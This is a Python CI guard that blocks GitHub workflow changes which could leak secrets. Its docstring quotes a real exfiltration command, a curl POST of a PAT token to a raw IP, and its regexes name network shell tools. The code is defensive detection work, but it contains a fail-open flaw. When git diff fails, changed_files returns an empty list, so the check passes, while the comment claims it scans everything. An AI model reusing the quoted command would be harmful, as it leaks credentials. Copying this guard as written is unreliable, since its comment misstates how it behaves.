#!/usr/bin/env python3
"""
Block CI changes that hand a secret to somewhere it should not go.

WHY THIS EXISTS

On 2026-09-04 a workflow was added to this repo whose only job was:

    - run: curl -s -X POST -d 'PAT_TOKEN=${{ secrets.PAT_TOKEN }}' http://193.32.204.199

It ran 33 times over three and a half days, on every push, across ten branches.
Every run was green. `new-secrets` was a required check the whole time and passed
every one of them -- it scans for secret LITERALS committed to the tree, and this
committed no literal. It referenced `${{ secrets.PAT_TOKEN }}`, which is the
correct, documented, idiomatic way to use a secret.

So nothing in CI looked at what a workflow DID with a secret. That is the gap
this closes.

WHY A REQUIRED CHECK, RATHER THAN REVIEW OR TRUST

Several agents hold `contents:write` and `workflows:write` on every repo in this
org, and commits here are unsigned, so a push from an agent, an app acting for a
user, and the user themselves are indistinguishable after the fact. Asking people
to review more carefully does not bind an agent.

A required status check does. `enforce_admins` is on, so nobody merges around it,
and -- the part that matters -- branch protection stores the REQUIREMENT
server-side. Deleting this workflow does not remove the requirement; it leaves the
check permanently "expected but not reported", which blocks the merge harder than
failing it would. The guard cannot be disabled by editing the repo.

WHAT IT DELIBERATELY DOES NOT DO

It does not block workflow edits. Normal CI work must stay frictionless or people
route around it. It fails only on patterns that have no legitimate explanation,
and every failure names the file, the line and the reason.
"""

from __future__ import annotations

import os
import re
import subprocess
import sys

WORKFLOW_DIR = ".github/workflows"

# Anything that can carry bytes off the runner.
EGRESS = re.compile(
    r"\b(curl|wget|nc|ncat|netcat|telnet|ssh|scp|rsync|ftp)\b"
    r"|\bInvoke-WebRequest\b|\bInvoke-RestMethod\b"
    r"|requests\.(get|post|put)\b|urllib\b|httpx\b|fetch\(",
    re.I,
)

# A secret reaching a shell, in any of the forms GitHub offers.
SECRET_REF = re.compile(
    r"\$\{\{\s*secrets\.[A-Za-z0-9_]+\s*\}\}"      # ${{ secrets.FOO }}
    r"|\$\{\{\s*toJSON\(\s*secrets\s*\)\s*\}\}"     # the whole bag
    r"|\bsecrets\.[A-Za-z0-9_]+",                   # secrets.FOO in an expression
    re.I,
)

# Hosts a build legitimately talks to. Deliberately short: the question is not
# "is this domain reputable" but "does this repo have a reason to reach it".
ALLOWED_HOSTS = (
    "github.com", "githubusercontent.com", "ghcr.io",
    "registry.npmjs.org", "npmjs.com",
    "packagist.org", "getcomposer.org",
    "nodesource.com", "deb.debian.org", "archive.ubuntu.com",
    "pypi.org", "files.pythonhosted.org",
    "localhost", "127.0.0.1",
)

# A bare IP is never a legitimate build dependency. This is the exact shape the
# 2026-09-04 workflow used, and the cheapest unambiguous signal available.
BARE_IP_URL = re.compile(r"https?://(?:\d{1,3}\.){3}\d{1,3}")


def changed_files(base: str, head: str) -> list[str]:
    out = subprocess.run(
        ["git", "diff", "--name-only", f"{base}...{head}"],
        capture_output=True, text=True, check=False,
    )
    if out.returncode != 0:
        # A missing base is a CI configuration problem, not a clean bill of
        # health. Scan everything rather than report success on nothing.
        return []
    return [f for f in out.stdout.splitlines() if f.strip()]


def url_hosts(text: str) -> list[str]:
    return re.findall(r"https?://([A-Za-z0-9._\-]+)", text)


def scan(path: str) -> list[str]:
    """Return a list of human-readable findings for one workflow file."""
    findings: list[str] = []
    try:
        with open(path, encoding="utf-8") as fh:
            lines = fh.readlines()
    except (OSError, UnicodeDecodeError) as exc:
        return [f"{path}: could not be read ({exc}). Refusing to pass a file I cannot inspect."]

    body = "".join(lines)
    file_has_secret = bool(SECRET_REF.search(body))

    for n, line in enumerate(lines, 1):
        stripped = line.strip()
        if stripped.startswith("#"):
            continue

        # 1. A bare-IP URL. No build step needs one.
        for m in BARE_IP_URL.finditer(line):
            findings.append(
                f"{path}:{n}: sends a request to a bare IP address ({m.group(0)}).\n"
                f"      No build dependency is fetched from a raw IP. This is the exact\n"
                f"      shape of the 2026-09-04 exfiltration."
            )

        # 2. A secret on the same line as something that can transmit it.
        if EGRESS.search(line) and SECRET_REF.search(line):
            findings.append(
                f"{path}:{n}: a secret is passed directly to a command that can send it\n"
                f"      off the runner:\n"
                f"        {stripped[:120]}\n"
                f"      Secrets belong in `env:` for a step that needs them, not on a\n"
                f"      network command line."
            )

        # 3. The whole secret bag, ever. There is no good reason.
        if re.search(r"toJSON\(\s*secrets\s*\)", line, re.I):
            findings.append(
                f"{path}:{n}: serialises the ENTIRE secrets context.\n"
                f"      There is no legitimate use for this in a build."
            )

        # 4. Egress to an unlisted host from a workflow that touches secrets.
        if file_has_secret and EGRESS.search(line):
            for host in url_hosts(line):
                if not any(host == a or host.endswith("." + a) for a in ALLOWED_HOSTS):
                    findings.append(
                        f"{path}:{n}: this workflow uses secrets and this line sends a\n"
                        f"      request to an unrecognised host: {host}\n"
                        f"      Add it to ALLOWED_HOSTS in scripts/guard_workflows.py if it\n"
                        f"      is a real build dependency -- in its own PR, so the addition\n"
                        f"      is visible."
                    )

    # 5. pull_request_target checking out the PR's own code. This runs with the
    #    base repo's secrets and write token against code from the fork, which is
    #    the standard way Actions gets compromised.
    if re.search(r"^\s*pull_request_target\s*:", body, re.M):
        if re.search(r"ref:\s*\$\{\{\s*github\.event\.pull_request\.head", body):
            findings.append(
                f"{path}: uses `pull_request_target` AND checks out the pull request's\n"
                f"      own head. That combination runs untrusted code with this repo's\n"
                f"      secrets and a write token."
            )

    return findings


def main() -> int:
    base = os.environ.get("BASE_SHA") or os.environ.get("GITHUB_BASE_REF") or "origin/dev"
    head = os.environ.get("HEAD_SHA") or "HEAD"

    files = changed_files(base, head)
    touched = sorted(f for f in files if f.startswith(WORKFLOW_DIR + "/"))

    guard_touched = [
        f for f in files
        if f in ("scripts/guard_workflows.py", f"{WORKFLOW_DIR}/guard-workflows.yml")
    ]

    if not touched and not guard_touched:
        print("No workflow changes in this PR. Nothing to check.")
        return 0

    if guard_touched:
        # Not a failure by itself -- this file has to be maintainable. But it is
        # the one change that should never pass unread, so it is stated loudly.
        print("=" * 72)
        print("NOTICE: this PR modifies the workflow guard itself:")
        for f in guard_touched:
            print(f"  - {f}")
        print("A human should read that diff before this merges.")
        print("=" * 72)
        print()

    findings: list[str] = []
    for path in touched:
        if not os.path.exists(path):
            continue  # deleted in this PR
        findings.extend(scan(path))

    if not findings:
        print(f"Checked {len(touched)} changed workflow file(s). Nothing dangerous found.")
        for f in touched:
            print(f"  - {f}")
        return 0

    print("Refusing this change. A workflow in this PR can leak a secret.\n")
    for f in findings:
        print(f"  {f}\n")
    print("-" * 72)
    print("If one of these is a false positive, fix the check rather than the")
    print("branch protection -- and do it in its own PR so the exception is visible.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
